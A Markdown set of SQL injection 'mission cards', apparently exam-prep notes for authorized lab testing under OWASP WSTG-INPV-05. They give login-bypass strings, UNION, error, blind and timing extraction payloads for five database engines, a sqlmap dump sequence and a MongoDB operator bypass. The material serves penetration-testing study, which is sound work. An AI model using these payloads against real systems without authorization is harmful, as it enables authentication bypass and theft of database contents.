# 🗂️ Draft 2 — SQLi Mission Cards

> **Mission:** answer the exact question, using the smallest reliable test. Authorized scope only · `WSTG-INPV-05`.
>
> **Card key:** 🟩 always · 🟨 conditional · ✅ exit condition · ⏭ next card.

## Mission strip

**01 Prepare** → **02 Probe** → **03 Route** → **04 Read / 05 Infer** → **06 Automate** → **07 Report**

Login? Open **02B** immediately. For count questions, repeat cards 01–03 for every relevant input. A clean quote, a failed tool run, or identical responses does not prove a parameter safe.

**Payload setup:** `1` is an example original value. Suffixes assume a single-quoted SQL context: append to the actual value; remove the first `'` in numeric context, or adapt quote/parentheses. `-- -` includes MySQL's required comment whitespace. Encode parameter values once in Burp; never blindly encode the full request. Replace `<...>` placeholders with discovered values.

---

## 🟩 01 · Prepare the request

**Do**

1. Select the question's target from the Phase 1 inventory: GET/POST/JSON, login/search, cookies and headers.
2. Send the original request to Burp Repeater. Capture its baseline body, status, redirect and stable content.
3. Copy the **clean Raw request**, including authentication, to a text file:

```bash
mkdir -p recon
mousepad recon/req-name.txt &
```

✅ Request and current session are reproducible. ⏭ **02**

---

## 🟩 02 · Probe one value at a time

**Do in Repeater:** compare each with baseline, then repeat true/false and reverse or vary the conditions.

```text
1'
1' AND '1'='1        string: true
1' AND '1'='2        string: false
1 AND 1=1            numeric: true
1 AND 1=2            numeric: false
```

Change quote or close parentheses when needed. A SQL error or behavioral change is a candidate; repeatable controls and a SQL-specific effect support confirmation.

### 🟨 02B · Login

Try in username and, if needed, password; keep the other field arbitrary. MySQL additionally supports `#` as a comment; `--` works across the five engines.

```text
' OR '1'='1'-- -
' OR 1=1-- -
admin'-- -
" OR "1"="1"-- -
```

✅ Verify a protected page actually loads, not merely a redirect or changed error. ⏭ **03**, or **07** if that is the answer.

---

## 🟩 03 · Route by observation

| What the response did | Interpretation | Open |
|---|---|---|
| Quote caused a DB error | Candidate, not proof | **03B**, then **04** |
| Repeated true/false differs | Blind boolean candidate | **05**, or **06** |
| UNION marker renders | Visible row channel | **04A** |
| Chosen value appears in an error | Error channel | **04B** |
| Repeated conditional delay only | Possible time oracle | **05B** |
| Identical, `403` or generic page | Inconclusive, possible filter | **Fix-it**, then next input |

### 🟨 03B · Identify the engine

Use error signatures or sqlmap; compare the true suffix with its `=0` control. Syntax can overlap, so corroborate rather than guessing.

| Engine | True suffix | Version expression |
|---|---|---|
| MySQL/MariaDB | `' AND LENGTH(DATABASE())>0-- -` | `@@version` |
| SQL Server | `' AND LEN(DB_NAME())>0-- -` | `@@version` |
| PostgreSQL | `' AND LENGTH(current_database())>0-- -` | `version()` |
| Oracle | `' AND LENGTH(SYS_CONTEXT('USERENV','DB_NAME'))>0-- -` | `banner FROM v$version` |
| SQLite | `' AND LENGTH(sqlite_version())>0-- -` | `sqlite_version()` |

Oracle uses `FROM dual` for a standalone table-less `SELECT`, not for normal predicates. A blind candidate can go directly to sqlmap without a manual fingerprint.

---

## 🟨 04A · Read a UNION row

**1 · Align.** Increase `ORDER BY` until the response changes; the previous number is a candidate count. Match it with `NULL`s. Replace each `NULL` with `'marker'` until it renders.

```text
' ORDER BY 1-- -
' UNION ALL SELECT NULL,NULL,NULL-- -
' UNION ALL SELECT NULL,NULL,NULL FROM dual-- -    Oracle
```

No marker? Try a false original condition or invalid original value; the page may show only original rows. A normal response alone does not confirm UNION.

**2 · Extract.** Every example below is a `SELECT` for **three columns, second visible**. Adapt count/position, prepend `' UNION ALL ` and append `-- -`.

| Engine | Version | Database |
|---|---|---|
| MySQL/MariaDB | `SELECT NULL,@@version,NULL` | `SELECT NULL,DATABASE(),NULL` |
| SQL Server | `SELECT NULL,@@version,NULL` | `SELECT NULL,DB_NAME(),NULL` |
| PostgreSQL | `SELECT NULL,version(),NULL` | `SELECT NULL,current_database(),NULL` |
| Oracle | `SELECT NULL,banner,NULL FROM v$version` | `SELECT NULL,SYS_CONTEXT('USERENV','DB_NAME'),NULL FROM dual` |
| SQLite | `SELECT NULL,sqlite_version(),NULL` | File-based; no equivalent server DB name |

| Engine | Tables | Columns |
|---|---|---|
| MySQL/MariaDB | `SELECT NULL,table_name,NULL FROM information_schema.tables WHERE table_schema=DATABASE()` | `SELECT NULL,column_name,NULL FROM information_schema.columns WHERE table_schema=DATABASE() AND table_name='<TABLE>'` |
| SQL Server / PostgreSQL | `SELECT NULL,table_name,NULL FROM information_schema.tables WHERE table_schema='<SCHEMA>'` | `SELECT NULL,column_name,NULL FROM information_schema.columns WHERE table_schema='<SCHEMA>' AND table_name='<TABLE>'` |
| Oracle | `SELECT NULL,table_name,NULL FROM all_tables WHERE owner='<SCHEMA>'` | `SELECT NULL,column_name,NULL FROM all_tab_columns WHERE owner='<SCHEMA>' AND table_name='<TABLE>'` |
| SQLite | `SELECT NULL,name,NULL FROM sqlite_master WHERE type='table'` | `SELECT NULL,name,NULL FROM pragma_table_info('<TABLE>')` |

For a row: `' UNION ALL SELECT NULL,<COLUMN>,NULL FROM <TABLE>-- -`. Qualify schema and cast non-text values if necessary. SQLite table-valued pragma requires 3.16+; Oracle names are often uppercase. For a numbered column use metadata `ordinal_position`, Oracle `column_id`, or SQLite `cid`.

**3 · Page if needed.** Insert a scalar expression into the visible column. `<OFFSET>` is zero-based; `<KEY>` must give a stable order.

| Engine | Scalar expression |
|---|---|
| MySQL/MariaDB, PostgreSQL, SQLite | `(SELECT <COLUMN> FROM <TABLE> ORDER BY <KEY> LIMIT 1 OFFSET <OFFSET>)` |
| SQL Server, Oracle 12c+ | `(SELECT <COLUMN> FROM <TABLE> ORDER BY <KEY> OFFSET <OFFSET> ROWS FETCH NEXT 1 ROWS ONLY)` |

Example: `' UNION ALL SELECT NULL,<EXPRESSION>,NULL-- -`; append `FROM dual` before the comment for Oracle. ✅ Required value visible. ⏭ **07**

---

## 🟨 04B · Read a forced error

```text
' AND extractvalue(1,concat(0x7e,(SELECT @@version)))-- -   MySQL/MariaDB
' AND 1=CONVERT(int,(SELECT @@version))-- -                  SQL Server
' AND 1=CAST((SELECT version()) AS int)-- -                  PostgreSQL
```

Substitute a single-row, single-column query. MySQL XML functions may not exist; conversion examples need nonnumeric text. For Oracle/SQLite use UNION, blind or sqlmap instead of assuming portable data-bearing errors. Slice truncated output with `SUBSTRING` (MySQL/SQL Server/PostgreSQL) or `SUBSTR` (Oracle/SQLite).

✅ The selected value, not just a generic `500`, appears. ⏭ **07**

---

## 🟨 05 · Infer a blind value

**Boolean:** a repeatable true/false difference is an oracle. Prefer **06**; if unavailable, put an engine-matched predicate into `' AND (<PREDICATE>)-- -`.

| Engine | First-character example |
|---|---|
| MySQL/MariaDB | `ASCII(SUBSTRING((SELECT DATABASE()),1,1))>77` |
| SQL Server | `ASCII(SUBSTRING((SELECT DB_NAME()),1,1))>77` |
| PostgreSQL | `ASCII(SUBSTRING((SELECT current_database()),1,1))>77` |
| Oracle | `ASCII(SUBSTR((SELECT SYS_CONTEXT('USERENV','DB_NAME') FROM dual),1,1))>77` |
| SQLite | `unicode(substr((SELECT sqlite_version()),1,1))>77` |

Vary position and threshold; the examples assume ASCII-compatible characters. For a table value constrain the subquery to one row.

### 🟨 05B · Timing, last resort

Compare several baselines and repeated true (`1=1`) versus false (`1=2`) controls in Repeater. Stop if the target becomes unstable.

```text
' AND IF(1=1,SLEEP(3),0)=0-- -                                                  MySQL/MariaDB
'; IF (1=1) WAITFOR DELAY '0:0:3'-- -                                            SQL Server, stacked
' AND (SELECT CASE WHEN (1=1) THEN (SELECT 1 FROM pg_sleep(3)) ELSE 1 END)=1-- -  PostgreSQL
' AND (CASE WHEN (1=1) THEN DBMS_PIPE.RECEIVE_MESSAGE('x',3) ELSE 1 END)=1-- -   Oracle, package access
```

SQLite has no built-in sleep; avoid expensive joins. If timing is the only oracle, **06** excludes it: replace `1=1` with an engine-matched predicate above and manually infer only the small answer, within budget. Do not use time-based sqlmap or bulk timing extraction on the exam network. ✅ Consistent control-based inference. ⏭ **07**

---

## 🟩 06 · Automate the repetitive work

Run one sqlmap instance at a time. Bash array preserves each argument; proxy is optional and requires Burp listening. Use the clean saved request.

```bash
SQLMAP=(sqlmap -r "recon/req-name.txt" -p "<PARAM>" --batch --technique=BEUQ --risk=1 --threads=2 --proxy="http://127.0.0.1:8080")
"${SQLMAP[@]}" --level=1
"${SQLMAP[@]}" --banner --current-db
"${SQLMAP[@]}" --dbs
"${SQLMAP[@]}" -D "<DB>" --tables
"${SQLMAP[@]}" -D "<DB>" -T "<TABLE>" --columns
"${SQLMAP[@]}" -D "<DB>" -T "<TABLE>" -C "<COLUMN>" --dump --where="<condition>"
```

Execute only what the question needs; omit `--where` if no row condition is known. DBMS capabilities vary, especially for SQLite. Retry detection once with `--level=3 --risk=1` after checking auth, token, parameter and proxy. `BEUQ` excludes `T` and `S` (stacked queries can use delays), so it misses stacked-only findings. Low risk does not guarantee harmlessness; avoid write operations.

✅ Exact answer retrieved. ⏭ **07**

---

## 🟨 07 · Special branch and finish

- **NoSQL symptom:** MongoDB error or operator-bearing input → try JSON field value `{"$ne":null}` in Burp; verify actual access. JSON alone is not evidence; sqlmap is not a MongoDB tool.
- **Out-of-band:** only if permitted and other channels fail; check callback reachability first. See [study notes](<../📝 notes.md>).
- **Evidence:** record endpoint, input, payload/control, engine if known, technique and answer. Copy clean request and output to host storage before a Kali reset.
- **Count:** revisit every relevant input and distinguish confirmed findings from candidates.

## 🧰 Fix-it card

| Blocker | Action |
|---|---|
| Nothing changes | Check context, encoding, session and other inputs; no difference is inconclusive. Consider **05B** only when warranted. |
| Responses vary | Repeat controls; exclude dynamic content, CSRF, caching and redirects. |
| Login only redirects | Confirm an authenticated page loads. |
| Count/marker fails | Retest count, every text-compatible position and original-row suppression; add Oracle `FROM dual`. |
| Type or missing schema | Cast to text; check engine, schema/owner, case, permissions and pagination. |
| Generic/truncated error | A generic error is not data; extract chunks or switch channels. |
| sqlmap misses/VM lags | Check raw request, `-p`, auth/CSRF and proxy; retry level 3 once; stop if unstable. Manual proof still counts. |
| Timing / `403` / reset | Repeat timing controls; check permissions/encoding/filter; restore request from host and refresh session. |

[Lite guide](<../🪶 phase-walkthrough-lite.md>) · [Cheatsheet](<../📜 cheatsheet.md>) · [Labs](<../🧪 LABS/SQLi.md>)
